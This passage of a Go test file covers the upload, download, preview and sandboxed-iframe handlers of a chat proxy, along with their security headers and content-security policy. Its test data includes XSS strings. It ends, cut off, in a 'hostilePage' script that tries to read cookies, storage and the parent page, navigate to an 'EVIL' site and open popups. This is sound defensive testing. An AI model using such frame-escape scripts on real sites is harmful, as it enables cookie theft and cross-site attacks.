package remoteproxy

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"mime/multipart"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"slices"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/stevegeek/lever/v2/internal/chatfiles"
)

// testMessage is a well-formed message id.
var testMessage = "3f2a6c1e-8b4d-4a2f-9c3e-1d2b3c4d5e6f." + strings.Repeat("a", 32)

const testUpload = "0123456789abcdef0123456789abcdef"

// The file half of fakeChat: uploads by name, and the files of testMessage
// in every room its login may read.
type fakeFiles struct {
	uploads map[string]string
	sent    []string // the files of the last post
	err     error    // the answer of every call
	files   []ChatFile
	data    string
	early   bool          // Upload answers before it read the body
	hold    chan struct{} // File waits for it
}

func (f *fakeChat) Upload(ctx context.Context, login, room, name string, body io.ReadCloser) (ChatUpload, error) {
	f.record(fmt.Sprintf("upload %s %s %s", login, room, name))
	if f.ff.early {
		go func() {
			_, _ = io.Copy(io.Discard, body)
			body.Close()
		}()
		return ChatUpload{}, f.ff.err
	}
	defer body.Close()
	raw, err := io.ReadAll(body)
	if err != nil {
		return ChatUpload{}, err
	}
	if f.ff.err != nil {
		return ChatUpload{}, f.ff.err
	}
	if !f.may(login, room) {
		return ChatUpload{}, errNotAllowed
	}
	f.mu.Lock()
	defer f.mu.Unlock()
	if f.ff.uploads == nil {
		f.ff.uploads = map[string]string{}
	}
	f.ff.uploads[name] = string(raw)
	return ChatUpload{ID: testUpload, Name: name, Size: int64(len(raw))}, nil
}

func (f *fakeChat) DropUpload(_ context.Context, login, room, id string) error {
	f.record("drop " + login + " " + room + " " + id)
	return f.ff.err
}

func (f *fakeChat) File(_ context.Context, login, room, message string, n int, view bool) (ChatFile, io.ReadCloser, error) {
	f.record(fmt.Sprintf("file %s %s %s %d %v", login, room, message, n, view))
	if f.ff.hold != nil {
		<-f.ff.hold
	}
	switch {
	case f.ff.err != nil:
		return ChatFile{}, nil, f.ff.err
	case !f.may(login, room):
		return ChatFile{}, nil, errNotAllowed
	case n >= len(f.ff.files):
		return ChatFile{}, nil, &ChatError{Status: http.StatusNotFound, Word: "not-found"}
	}
	x := f.ff.files[n]
	x.N, x.Size = n, int64(len(f.ff.data))
	return x, io.NopCloser(strings.NewReader(f.ff.data)), nil
}

// filesConfig is chatConfig with files on (64 bytes, pdf/xlsm/txt/html).
func filesConfig(t *testing.T) (Config, *fakeChat) {
	t.Helper()
	fc := newFakeChat()
	cfg := chatAPIConfig(t, nil, fc)
	cfg.Operators = []string{chatOp}
	cfg.Files = &FilesConfig{MaxBytes: 64, Extensions: []string{"pdf", "xlsm", "txt", "html"}}
	return cfg, fc
}

func uploadDo(h http.Handler, login, room, ctype string, body io.Reader, hdr ...string) *httptest.ResponseRecorder {
	req := proxyRequest("POST", "/lever/api/rooms/"+room+"/files", body)
	req.Header.Set("Tailscale-User-Login", login)
	req.Header.Set("Content-Type", ctype)
	req.Header.Set("Origin", "https://"+testServeHost)
	req.Header.Set("Sec-Fetch-Site", "same-origin")
	req.Header.Set(uploadHeader, "1")
	for i := 0; i+1 < len(hdr); i += 2 {
		if hdr[i+1] == "" {
			req.Header.Del(hdr[i])
		} else {
			req.Header.Set(hdr[i], hdr[i+1])
		}
	}
	rw := httptest.NewRecorder()
	h.ServeHTTP(rw, req)
	return rw
}

func upload(t *testing.T, h http.Handler, login, room, name, content string, hdr ...string) *httptest.ResponseRecorder {
	t.Helper()
	ct, b := multipartBody(t, [3]string{"file", name, content})
	return uploadDo(h, login, room, ct, b, hdr...)
}

func errorOf(rw *httptest.ResponseRecorder) string {
	var e struct {
		Error string `json:"error"`
	}
	_ = json.Unmarshal(rw.Body.Bytes(), &e)
	return e.Error
}

func filePath(room, sub string) string {
	return "/lever/api/rooms/" + room + "/messages/" + testMessage + "/files/" + sub
}

func framePath(room string) string { return fileFramePrefix + room + "/" + testMessage + "/0" }

// framed are the headers of a browser that loads an iframe of this origin's
// page.
var framed = []string{"Sec-Fetch-Site", "same-origin", "Sec-Fetch-Mode", "navigate", "Sec-Fetch-Dest", "iframe"}

func TestUpload(t *testing.T) {
	cfg, fc := filesConfig(t)
	var lines lockedLines
	cfg.Audit = lines.add
	h := newTestHandler(cfg)
	rw := upload(t, h, "c@x", roomCW1, "Report (final).pdf", "%PDF-1.7")
	if rw.Code != http.StatusCreated || strings.TrimSpace(rw.Body.String()) != `{"id":"`+testUpload+`","name":"Report _final_.pdf","size":8}` {
		t.Fatalf("%d %s", rw.Code, rw.Body)
	}
	if fc.ff.uploads["Report _final_.pdf"] != "%PDF-1.7" || lines.last().Decision != DecisionFileUpload {
		t.Fatalf("%v %+v", fc.ff.uploads, lines.last())
	}
	if rw := sendRow(h, "c@x", "DELETE", "/lever/api/rooms/"+roomCW1+"/files/"+testUpload); rw.Code != http.StatusNoContent {
		t.Fatalf("drop: %d %s", rw.Code, rw.Body)
	}
	if got := fc.got(); got[len(got)-1] != "drop c@x "+roomCW1+" "+testUpload {
		t.Fatalf("%v", got)
	}
}

// sendRow is a same-origin request with no body.
func sendRow(h http.Handler, login, method, target string) *httptest.ResponseRecorder {
	return chatDo(h, login, method, target, "Origin", "https://"+testServeHost, "Sec-Fetch-Site", "same-origin")
}

// Each refusal, before the broker is asked or reads a byte where it can be.
func TestUploadRefusals(t *testing.T) {
	big := strings.Repeat("x", 65)
	for name, tc := range map[string]struct {
		set   func(*Config)
		do    func(h http.Handler) *httptest.ResponseRecorder
		code  int
		word  string
		asked bool
	}{
		"files off": {set: func(c *Config) { c.Files = nil }, code: 404, word: "off"},
		"login off": {set: func(c *Config) { c.Files.Excluded = []string{"C@X"} }, code: 404, word: "off"},
		"uploads":   {set: func(c *Config) { c.Files.NoUploads = true }, code: 403, word: "uploads-off"},
		"no header": {do: func(h http.Handler) *httptest.ResponseRecorder {
			return upload(t, h, "c@x", roomCW1, "a.pdf", "x", uploadHeader, "")
		}, code: 403, word: "origin"},
		"no origin": {do: func(h http.Handler) *httptest.ResponseRecorder {
			return upload(t, h, "c@x", roomCW1, "a.pdf", "x", "Origin", "")
		}, code: 403, word: "origin"},
		"type":    {do: func(h http.Handler) *httptest.ResponseRecorder { return upload(t, h, "c@x", roomCW1, "a.svg", "x") }, code: 415, word: "extension"},
		"no type": {do: func(h http.Handler) *httptest.ResponseRecorder { return upload(t, h, "c@x", roomCW1, "a", "x") }, code: 415, word: "extension"},
		"not a form": {do: func(h http.Handler) *httptest.ResponseRecorder {
			return uploadDo(h, "c@x", roomCW1, "application/pdf", strings.NewReader("x"))
		}, code: 400, word: "bad-form"},
		"declared size": {do: func(h http.Handler) *httptest.ResponseRecorder {
			return upload(t, h, "c@x", roomCW1, "a.pdf", strings.Repeat("x", 64+formOverhead))
		}, code: 413, word: "too-large"},
		"not a room":     {do: func(h http.Handler) *httptest.ResponseRecorder { return upload(t, h, "c@x", "room-x", "a.pdf", "x") }, code: 404, word: "not-found"},
		"another's room": {do: func(h http.Handler) *httptest.ResponseRecorder { return upload(t, h, "c@x", roomOpW1, "a.pdf", "x") }, code: 403, word: "not-allowed", asked: true},
		"another field": {do: func(h http.Handler) *httptest.ResponseRecorder {
			ct, b := multipartBody(t, [3]string{"clip", "a.pdf", "x"})
			return uploadDo(h, "c@x", roomCW1, ct, b)
		}, code: 400, word: "bad-form"},
		"two files": {do: func(h http.Handler) *httptest.ResponseRecorder {
			ct, b := multipartBody(t, [3]string{"file", "a.pdf", "x"}, [3]string{"file", "b.pdf", "y"})
			return uploadDo(h, "c@x", roomCW1, ct, b)
		}, code: 400, word: "bad-form", asked: true},
		"broken off": {do: func(h http.Handler) *httptest.ResponseRecorder {
			ct, b := multipartBody(t, [3]string{"file", "a.pdf", big})
			return uploadDo(h, "c@x", roomCW1, ct, strings.NewReader(b.String()[:b.Len()-10]))
		}, code: 400, word: "bad-form", asked: true},
	} {
		cfg, fc := filesConfig(t)
		if tc.set != nil {
			tc.set(&cfg)
		}
		if tc.do == nil {
			tc.do = func(h http.Handler) *httptest.ResponseRecorder { return upload(t, h, "c@x", roomCW1, "a.pdf", "x") }
		}
		rw := tc.do(newTestHandler(cfg))
		if rw.Code != tc.code || errorOf(rw) != tc.word {
			t.Errorf("%s: %d %s, want %d %s", name, rw.Code, rw.Body, tc.code, tc.word)
		}
		if asked := len(fc.got()) > 0; asked != tc.asked || len(fc.ff.uploads) != 0 {
			t.Errorf("%s: asked %v, uploads %v", name, fc.got(), fc.ff.uploads)
		}
	}
}

// The broker's words reach the page, and no word it does not know.
func TestFileRefusalWords(t *testing.T) {
	for word, want := range map[string]string{"quota": "quota", "too-large": "too-large", "extension": "extension", "off": "off",
		"not-allowed": "not-allowed", "secret text": "unavailable", "": "unavailable"} {
		cfg, fc := filesConfig(t)
		fc.ff.err = &ChatError{Status: http.StatusTeapot, Word: word}
		h := newTestHandler(cfg)
		if rw := upload(t, h, "c@x", roomCW1, "a.pdf", "x"); errorOf(rw) != want || rw.Code != fileWords[want] {
			t.Errorf("upload %q: %d %s", word, rw.Code, rw.Body)
		}
	}
	for word, code := range map[string]int{"no-file": 409, "full": 507, "quota": 429, "busy": 429} {
		cfg, fc := filesConfig(t)
		fc.sendErr = &ChatError{Status: code, Word: word}
		if rw := chatPost(newTestHandler(cfg), "c@x", roomPath(roomCW1, "messages"), `{"text":"","key":"k","files":["`+testUpload+`"]}`); rw.Code != code || errorOf(rw) != word {
			t.Errorf("send %q: %d %s", word, rw.Code, rw.Body)
		}
	}
}

// A body that misses its deadline is "timeout", wherever the read stops.
func TestUploadBodyDeadlineIsATimeout(t *testing.T) {
	cfg, _ := filesConfig(t)
	h := newTestHandler(cfg)
	ct, full := multipartBody(t, [3]string{"file", "a.pdf", "0123456789"})
	whole := full.String()
	head := whole[:strings.Index(whole, "0123")]
	for name, body := range map[string]string{"before the part": "", "in the file": head + "01234", "after the file": whole[:strings.LastIndex(whole, "--")]} {
		if rw := uploadDo(h, "c@x", roomCW1, ct, &deadlineBody{strings.NewReader(body)}); rw.Code != http.StatusRequestTimeout || errorOf(rw) != "timeout" {
			t.Errorf("%s: %d %s", name, rw.Code, rw.Body)
		}
	}
}

// An early answer of the broker ends the read of the body before the
// handler returns, over a real connection with a sender that stalls.
func TestUploadRefusedEarly(t *testing.T) {
	cfg, fc := filesConfig(t)
	cfg.Files.MaxBytes = 1 << 20
	fc.ff.early, fc.ff.err = true, &ChatError{Status: 429, Word: "quota"}
	h := newTestHandler(cfg)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		r.Host = testServeHost
		h.ServeHTTP(w, r)
	}))
	defer srv.Close()
	pr, pw := io.Pipe()
	defer pw.Close()
	ct, b := multipartBody(t, [3]string{"file", "a.pdf", strings.Repeat("x", 4096)})
	go func() { _, _ = pw.Write(b.Bytes()[:b.Len()/2]) }()
	req, _ := http.NewRequest("POST", srv.URL+"/lever/api/rooms/"+roomCW1+"/files", pr)
	for k, v := range map[string]string{"Tailscale-User-Login": "c@x", "Content-Type": ct, "Origin": "https://" + testServeHost, uploadHeader: "1"} {
		req.Header.Set(k, v)
	}
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	resp, err := srv.Client().Do(req.WithContext(ctx))
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode == http.StatusCreated {
		t.Fatal(resp.Status)
	}
}

func TestFileRatesAndTurns(t *testing.T) {
	cfg, fc := filesConfig(t)
	fc.ff.files, fc.ff.data = []ChatFile{{Name: "a.txt", Kind: chatfiles.KindText, Preview: true}}, "x"
	h := newTestHandler(cfg)
	g := h.(*gate)
	g.files.turnWait = 10 * time.Millisecond
	fc.ff.hold = make(chan struct{})
	out := make(chan int, fileReadsAtOnce)
	for range fileReadsAtOnce {
		go func() { out <- chatDo(h, "c@x", "GET", filePath(roomCW1, "0")).Code }()
	}
	for end := time.Now().Add(10 * time.Second); len(fc.got()) < fileReadsAtOnce && time.Now().Before(end); {
		time.Sleep(time.Millisecond)
	}
	if rw := chatDo(h, "c@x", "GET", filePath(roomCW1, "0")); rw.Code != 429 || errorOf(rw) != "busy" {
		t.Fatalf("one login holds any number of reads: %d %s", rw.Code, rw.Body)
	}
	close(fc.ff.hold)
	for range fileReadsAtOnce {
		if c := <-out; c != 200 {
			t.Fatal(c)
		}
	}
	for range fileReadsPerMinute {
		g.files.reads.take("c@x", time.Now())
	}
	if rw := chatDo(h, "c@x", "GET", filePath(roomCW1, "0")); rw.Code != 429 || errorOf(rw) != "rate" {
		t.Fatalf("%d %s", rw.Code, rw.Body)
	}
	for range uploadsPerHour {
		g.files.uploads.take("c@x", time.Now())
	}
	if rw := upload(t, h, "c@x", roomCW1, "a.pdf", "x"); rw.Code != 429 || errorOf(rw) != "rate" {
		t.Fatalf("%d %s", rw.Code, rw.Body)
	}
	if rw := chatDo(h, chatOp, "GET", filePath(roomOpW1, "0")); rw.Code != 200 {
		t.Fatalf("another login: %d", rw.Code)
	}
}

// A post names its uploads; a login or an instance without uploads names none.
func TestPostWithFiles(t *testing.T) {
	body := `{"text":"","key":"k","files":["` + testUpload + `"]}`
	cfg, fc := filesConfig(t)
	if rw := chatPost(newTestHandler(cfg), "c@x", roomPath(roomCW1, "messages"), body); rw.Code != http.StatusCreated || !slices.Equal(fc.ff.sent, []string{testUpload}) {
		t.Fatalf("%d %s %v", rw.Code, rw.Body, fc.ff.sent)
	}
	for want, set := range map[string]func(*FilesConfig){"off": func(c *FilesConfig) { c.Excluded = []string{"c@x"} }, "uploads-off": func(c *FilesConfig) { c.NoUploads = true }} {
		cfg, fc := filesConfig(t)
		set(cfg.Files)
		if rw := chatPost(newTestHandler(cfg), "c@x", roomPath(roomCW1, "messages"), body); errorOf(rw) != want || len(fc.got()) != 0 {
			t.Errorf("%s: %d %s", want, rw.Code, rw.Body)
		}
	}
}

// The page's fields, and what a login that may not use files reads.
func TestMessageFilesInTheHistory(t *testing.T) {
	cfg, fc := filesConfig(t)
	page := ChatPage{Messages: []ChatMessage{{ID: testMessage, FromKind: "agent", From: "w1", Time: t0, PreviewsOff: true,
		Files: []ChatFile{{N: 0, Name: "a.html", Size: 3, Kind: "page", Preview: true}}}}}
	fc.setPage("c@x", roomCW1, page)
	want := `"files":[{"n":0,"name":"a.html","size":3,"kind":"page","preview":true}],"previewsOff":true`
	if rw := chatDo(newTestHandler(cfg), "c@x", "GET", roomPath(roomCW1, "messages")); !strings.Contains(rw.Body.String(), want) {
		t.Fatalf("%s", rw.Body)
	}
	cfg.Files.Excluded = []string{"c@x"}
	h := newTestHandler(cfg)
	if rw := chatDo(h, "c@x", "GET", roomPath(roomCW1, "messages")); strings.Contains(rw.Body.String(), `"preview":true`) || !strings.Contains(rw.Body.String(), "a.html") {
		t.Fatalf("%s", rw.Body)
	}
	if rw := chatDo(h, "c@x", "GET", chatAgentsPath); strings.Contains(rw.Body.String(), `"files"`) {
		t.Fatalf("%s", rw.Body)
	}
}

func TestAgentsAnswerCarriesTheFilesConfig(t *testing.T) {
	cfg, _ := filesConfig(t)
	if rw := chatDo(newTestHandler(cfg), "c@x", "GET", chatAgentsPath); !strings.Contains(rw.Body.String(),
		`"files":{"maxBytes":64,"extensions":["pdf","xlsm","txt","html"],"uploads":true,"scripts":true}`) {
		t.Fatalf("%s", rw.Body)
	}
	cfg.Files.NoUploads, cfg.Files.NoScripts = true, true
	if rw := chatDo(newTestHandler(cfg), "c@x", "GET", chatAgentsPath); !strings.Contains(rw.Body.String(), `"uploads":false,"scripts":false`) {
		t.Fatalf("%s", rw.Body)
	}
}

// fileHeaders are the headers of every answer with a file's bytes, and of
// every refusal: want is what differs.
func checkFileHeaders(t *testing.T, name string, rw *httptest.ResponseRecorder, want map[string]string) {
	t.Helper()
	all := map[string]string{"X-Content-Type-Options": "nosniff", "X-Frame-Options": "DENY", "Referrer-Policy": "no-referrer",
		"Cache-Control": "no-store", "Cross-Origin-Resource-Policy": "same-origin", "Content-Security-Policy": inertDocument,
		"Access-Control-Allow-Origin": "", "Set-Cookie": "", "Content-Disposition": ""}
	for k, v := range want {
		all[k] = v
	}
	for k, v := range all {
		if got := rw.Header().Get(k); got != v {
			t.Errorf("%s: %s = %q, want %q", name, k, got, v)
		}
	}
}

func TestDownload(t *testing.T) {
	cfg, fc := filesConfig(t)
	var lines lockedLines
	cfg.Audit = lines.add
	h := newTestHandler(cfg)
	// Whatever the file is, and also with no preview.
	for _, f := range []ChatFile{{Name: "a.html", Kind: "page", Preview: true}, {Name: "a.png", Kind: "image"}, {Name: "a.pdf", Kind: "pdf"}} {
		fc.ff.files, fc.ff.data = []ChatFile{f}, "<script>alert(1)</script>"
		rw := chatDo(h, "c@x", "GET", filePath(roomCW1, "0"))
		if rw.Code != http.StatusOK || rw.Body.String() != fc.ff.data {
			t.Fatalf("%d %s", rw.Code, rw.Body)
		}
		checkFileHeaders(t, f.Name, rw, map[string]string{"Content-Type": "application/octet-stream", "Content-Disposition": contentDisposition(f.Name),
			"Content-Length": "25"})
	}
	if l := lines.last(); l.Decision != DecisionFileDownload || l.MessageID != testMessage {
		t.Fatalf("%+v", l)
	}
	if rw := chatDo(h, "c@x", "HEAD", filePath(roomCW1, "0")); rw.Code != 200 || rw.Body.Len() != 0 {
		t.Fatalf("HEAD: %d %s", rw.Code, rw.Body)
	}
}

func TestView(t *testing.T) {
	cfg, fc := filesConfig(t)
	h := newTestHandler(cfg)
	for f, mt := range map[ChatFile]string{
		{Name: "a.png", Kind: "image", Preview: true}:   "image/png",
		{Name: "a.JPG", Kind: "image", Preview: true}:   "image/jpeg",
		{Name: "a.md", Kind: "markdown", Preview: true}: "text/plain; charset=utf-8",
		{Name: "a.csv", Kind: "csv", Preview: true}:     "text/plain; charset=utf-8",
		{Name: "a.html", Kind: "page", Preview: true}:   "",
		{Name: "a.svg", Kind: "image", Preview: true}:   "", // no type of ours
		{Name: "a.pdf", Kind: "pdf", Preview: true}:     "",
		{Name: "a.png", Kind: "image"}:                  "",
	} {
		fc.ff.files, fc.ff.data = []ChatFile{f}, "<script>"
		rw := chatDo(h, "c@x", "GET", filePath(roomCW1, "0/view"))
		if mt == "" {
			if rw.Code != http.StatusForbidden || errorOf(rw) != "no-preview" {
				t.Errorf("%+v: %d %s", f, rw.Code, rw.Body)
			}
			checkFileHeaders(t, f.Name, rw, map[string]string{"Content-Type": "application/json"})
			continue
		}
		if rw.Code != http.StatusOK || rw.Body.String() != "<script>" {
			t.Errorf("%+v: %d %s", f, rw.Code, rw.Body)
		}
		checkFileHeaders(t, f.Name, rw, map[string]string{"Content-Type": mt, "Content-Disposition": "inline"})
	}
	if got := fc.got(); !strings.HasSuffix(got[0], " true") {
		t.Fatalf("the broker is not told that the file is shown: %v", got)
	}
}

// The document's policy names no source but what the document holds itself.
func TestFramePolicy(t *testing.T) {
	for _, scripts := range []bool{true, false} {
		var names []string
		for _, d := range strings.Split(frameCSP(scripts), ";") {
			f := strings.Fields(d)
			names = append(names, f[0])
			want := map[string][]string{"default-src": {"'none'"}, "script-src": {"'unsafe-inline'"}, "style-src": {"'unsafe-inline'"},
				"img-src": {"data:"}, "font-src": {"data:"}, "media-src": {"data:"}, "webrtc": {"'block'"}, "base-uri": {"'none'"},
				"form-action": {"'none'"}, "frame-ancestors": {"'self'"}, "sandbox": {"allow-scripts"}}
			if !scripts {
				want["script-src"], want["sandbox"] = []string{"'none'"}, []string{}
			}
			if w, ok := want[f[0]]; !ok || !slices.Equal(w, f[1:]) {
				t.Errorf("scripts %v: directive %q", scripts, d)
			}
		}
		if len(names) != 11 || names[0] != "sandbox" {
			t.Errorf("scripts %v: %v", scripts, names)
		}
	}
}

func TestFrame(t *testing.T) {
	cfg, fc := filesConfig(t)
	fc.ff.files, fc.ff.data = []ChatFile{{Name: "a.html", Kind: "page", Preview: true}}, "<script>1</script>"
	h := newTestHandler(cfg)
	rw := chatDo(h, "c@x", "GET", framePath(roomCW1), framed...)
	if rw.Code != http.StatusOK || rw.Body.String() != fc.ff.data {
		t.Fatalf("%d %s", rw.Code, rw.Body)
	}
	checkFileHeaders(t, "frame", rw, map[string]string{"Content-Type": "text/html; charset=utf-8", "Content-Security-Policy": frameCSP(true), "X-Frame-Options": "SAMEORIGIN"})

	// Any other load gets no document, and the broker is not asked.
	n := len(fc.got())
	for name, hdr := range map[string][]string{
		"a tab":              {"Sec-Fetch-Site", "same-origin", "Sec-Fetch-Mode", "navigate", "Sec-Fetch-Dest", "document"},
		"typed":              {"Sec-Fetch-Site", "none", "Sec-Fetch-Mode", "navigate", "Sec-Fetch-Dest", "document"},
		"a frame of none":    {"Sec-Fetch-Site", "none", "Sec-Fetch-Dest", "iframe"},
		"no headers":         nil,
		"an object":          {"Sec-Fetch-Site", "same-origin", "Sec-Fetch-Dest", "object"},
		"a fetch":            {"Sec-Fetch-Site", "same-origin", "Sec-Fetch-Mode", "cors", "Sec-Fetch-Dest", "empty"},
		"another site":       {"Sec-Fetch-Site", "cross-site", "Sec-Fetch-Mode", "navigate", "Sec-Fetch-Dest", "iframe"},
		"a neighbour's":      {"Sec-Fetch-Site", "same-site", "Sec-Fetch-Mode", "navigate", "Sec-Fetch-Dest", "iframe"},
		"another site's tab": {"Sec-Fetch-Site", "cross-site", "Sec-Fetch-Mode", "navigate", "Sec-Fetch-Dest", "document"},
	} {
		rw := chatDo(h, "c@x", "GET", framePath(roomCW1), hdr...)
		if rw.Code != http.StatusForbidden || strings.Contains(rw.Body.String(), "<script>") || rw.Header().Get("X-Frame-Options") != "DENY" ||
			!strings.Contains(rw.Header().Get("Content-Security-Policy"), "default-src 'none'") {
			t.Errorf("%s: %d %v %s", name, rw.Code, rw.Header(), rw.Body)
		}
	}
	if len(fc.got()) != n {
		t.Errorf("the broker was asked: %v", fc.got()[n:])
	}

	// A refusal inside the frame says why, as text under the same policy
	// without scripts.
	refused := map[string]string{"Content-Type": "text/plain; charset=utf-8", "Content-Security-Policy": frameCSP(false), "X-Frame-Options": "SAMEORIGIN"}
	for name, f := range map[string]ChatFile{"a closed agent's": {Name: "a.html", Kind: "page"}, "a picture": {Name: "a.png", Kind: "image", Preview: true}} {
		fc.ff.files = []ChatFile{f}
		rw := chatDo(h, "c@x", "GET", framePath(roomCW1), framed...)
		if rw.Code != http.StatusForbidden || strings.Contains(rw.Body.String(), "<script>") {
			t.Errorf("%s: %d %s", name, rw.Code, rw.Body)
		}
		checkFileHeaders(t, name, rw, refused)
	}
	fc.ff.err = &ChatError{Status: http.StatusGone, Word: "gone"}
	rw = chatDo(h, "c@x", "GET", framePath(roomCW1), framed...)
	if rw.Code != http.StatusGone || !strings.Contains(rw.Body.String(), "30 days") {
		t.Errorf("%d %s", rw.Code, rw.Body)
	}
	checkFileHeaders(t, "gone", rw, refused)

	cfg.Files.NoScripts, fc.ff.err, fc.ff.files = true, nil, []ChatFile{{Name: "a.html", Kind: "page", Preview: true}}
	if rw := chatDo(newTestHandler(cfg), "c@x", "GET", framePath(roomCW1), framed...); rw.Header().Get("Content-Security-Policy") != frameCSP(false) {
		t.Errorf("scripts off: %v", rw.Header())
	}
}

// Every read route: who, where and what does not exist.
func TestFileReadRefusals(t *testing.T) {
	for _, p := range []struct {
		path func(room string) string
		hdr  []string
	}{
		{func(room string) string { return filePath(room, "0") }, nil},
		{func(room string) string { return filePath(room, "0/view") }, nil},
		{framePath, framed},
	} {
		for name, tc := range map[string]struct {
			set  func(*Config, *fakeChat)
			room string
			code int
		}{
			"files off":      {func(c *Config, _ *fakeChat) { c.Files = nil }, roomCW1, 404},
			"login off":      {func(c *Config, _ *fakeChat) { c.Files.Excluded = []string{"c@x"} }, roomCW1, 404},
			"another's room": {func(*Config, *fakeChat) {}, roomOpW1, 403},
			"no room":        {func(*Config, *fakeChat) {}, "room-x", 404},
			"no such file":   {func(_ *Config, f *fakeChat) { f.ff.files = nil }, roomCW1, 404},
			"gone":           {func(_ *Config, f *fakeChat) { f.ff.err = &ChatError{Status: 410, Word: "gone"} }, roomCW1, 410},
			"down":           {func(_ *Config, f *fakeChat) { f.ff.err = io.ErrUnexpectedEOF }, roomCW1, 503},
		} {
			cfg, fc := filesConfig(t)
			fc.ff.files, fc.ff.data = []ChatFile{{Name: "a.html", Kind: "page", Preview: true}}, "secret"
			tc.set(&cfg, fc)
			rw := chatDo(newTestHandler(cfg), "c@x", "GET", p.path(tc.room), p.hdr...)
			if rw.Code != tc.code || strings.Contains(rw.Body.String(), "secret") || rw.Header().Get("X-Content-Type-Options") != "nosniff" {
				t.Errorf("%s %s: %d %s", p.path("R"), name, rw.Code, rw.Body)
			}
			if csp := rw.Header().Get("Content-Security-Policy"); !strings.Contains(csp, "default-src 'none'") && !strings.Contains(csp, "sandbox") {
				t.Errorf("%s %s: CSP %q", p.path("R"), name, csp)
			}
		}
	}
	cfg, _ := filesConfig(t)
	h := newTestHandler(cfg)
	for _, bad := range []string{filePath(roomCW1, "8"), filePath(roomCW1, "00"), filePath(roomCW1, "-1"), filePath(roomCW1, "x"),
		"/lever/api/rooms/" + roomCW1 + "/messages/nope/files/0", "/lever/api/files/w1"} {
		if rw := chatDo(h, "c@x", "GET", bad); rw.Code != http.StatusNotFound {
			t.Errorf("%s: %d", bad, rw.Code)
		}
	}
}

// The page of one file runs lever's own scripts only, frames only a file's
// document, and is framed by nothing.
func TestFilePage(t *testing.T) {
	cfg, _ := filesConfig(t)
	h := newTestHandler(cfg)
	path := "/lever/file/" + roomCW1 + "/" + testMessage + "/0"
	rw := chatDo(h, "c@x", "GET", path, "Sec-Fetch-Site", "same-origin", "Sec-Fetch-Mode", "navigate", "Sec-Fetch-Dest", "document")
	csp := rw.Header().Get("Content-Security-Policy")
	if rw.Code != http.StatusOK || rw.Header().Get("X-Frame-Options") != "DENY" || rw.Header().Get("X-Content-Type-Options") != "nosniff" {
		t.Fatalf("%d %v", rw.Code, rw.Header())
	}
	for _, need := range []string{"default-src 'none'", "; frame-src mac.ts.net/lever/view/", "frame-ancestors 'none'", "form-action 'none'",
		"script-src mac.ts.net/lever/base.js mac.ts.net/lever/chatcore.js mac.ts.net/lever/file.js mac.ts.net/lever/fileview.js;", "trusted-types 'none'"} {
		if !strings.Contains(csp, need) {
			t.Errorf("the policy lacks %q: %s", need, csp)
		}
	}
	if strings.Contains(csp, "unsafe") {
		t.Errorf("%s", csp)
	}
	cfg.Files.Excluded = []string{"c@x"}
	if rw := chatDo(newTestHandler(cfg), "c@x", "GET", path); rw.Code != http.StatusNotFound {
		t.Fatalf("login off: %d", rw.Code)
	}
}

// With files on, the chat page may frame a file's document of its own
// origin, by its path.
func TestChatPageFramesFiles(t *testing.T) {
	cfg, _ := filesConfig(t)
	if csp := chatDo(newTestHandler(cfg), "c@x", "GET", chatPagePath).Header().Get("Content-Security-Policy"); !strings.Contains(csp, "frame-src mac.ts.net/lever/view/;") {
		t.Fatalf("%s", csp)
	}
	cfg.Files = nil
	if csp := chatDo(newTestHandler(cfg), "c@x", "GET", chatPagePath).Header().Get("Content-Security-Policy"); strings.Contains(csp, "frame-src") {
		t.Fatalf("%s", csp)
	}
}

func multipartBody(t *testing.T, parts ...[3]string) (string, *bytes.Buffer) {
	t.Helper()
	var b bytes.Buffer
	mw := multipart.NewWriter(&b)
	for _, p := range parts {
		var w io.Writer
		var err error
		if p[1] == "" {
			w, err = mw.CreateFormField(p[0])
		} else {
			w, err = mw.CreateFormFile(p[0], p[1])
		}
		if err != nil {
			t.Fatal(err)
		}
		_, _ = io.WriteString(w, p[2])
	}
	_ = mw.Close()
	return mw.FormDataContentType(), &b
}

func TestContentDisposition(t *testing.T) {
	for name, want := range map[string]string{
		"a.pdf":      `attachment; filename="a.pdf"; filename*=UTF-8''a.pdf`,
		"a b-c.xlsm": `attachment; filename="a b-c.xlsm"; filename*=UTF-8''a%20b-c.xlsm`,
		"_CON.pdf":   `attachment; filename="_CON.pdf"; filename*=UTF-8''_CON.pdf`,
	} {
		if got := contentDisposition(name); got != want {
			t.Errorf("%q: %s", name, got)
		}
	}
}

func TestContentDispositionRefusesAnUnsanitizedName(t *testing.T) {
	if got := contentDisposition(`a"b.pdf`); got != `attachment; filename="file"; filename*=UTF-8''file` {
		t.Fatal(got)
	}
}

func TestFileBodyDeadlineScalesWithMaxBytes(t *testing.T) {
	for maxBytes, want := range map[int64]time.Duration{
		64:        10 * time.Minute,
		25 << 20:  10*time.Minute + 400*time.Second,
		100 << 20: 10*time.Minute + 1600*time.Second,
		1 << 30:   time.Hour,
	} {
		s := newFilesState(FilesConfig{MaxBytes: maxBytes})
		if got := s.bodyDeadline(); got != want {
			t.Errorf("max_bytes %d: %v, want %v", maxBytes, got, want)
		}
	}
}

type deadlineBody struct{ r io.Reader }

func (d *deadlineBody) Read(p []byte) (int, error) {
	n, err := d.r.Read(p)
	if err == io.EOF {
		return n, os.ErrDeadlineExceeded
	}
	return n, err
}

// hostilePage is an HTML file whose script tries every way out of its frame
// it knows, one after the other, and tells the page around it what it got.
// EVIL is another site, LEVER this one.
const hostilePage = `<!doctype html><title>x</title><h1>Report</h1><script>
(async () => {
  const got = {};
  const attempt = async (name, f) => {
    try { got[name] = String(await f()).slice(0, 200); } catch (e) { got[name] = 'refused'; }
  };
  const wait = (ms) => new Promise((r) => setTimeout(r, ms));
  await attempt('origin', () => self.origin);
  await attempt('cookie', () => document.cookie);
  await attempt('storage', () => localStorage.length);
  await attempt('parent', () => parent.document.title);
  await attempt('top', () => { top.location.href = 'EVIL/top'; return 'set'; });
  await attempt('popup', () => window.open('EVIL/popup') === null ? 'refused' : 'opened');
  for (const [name, base] of [['evil', 'EVIL'], ['lever', 'LEVER/lever/api/agents?from=frame']]) {
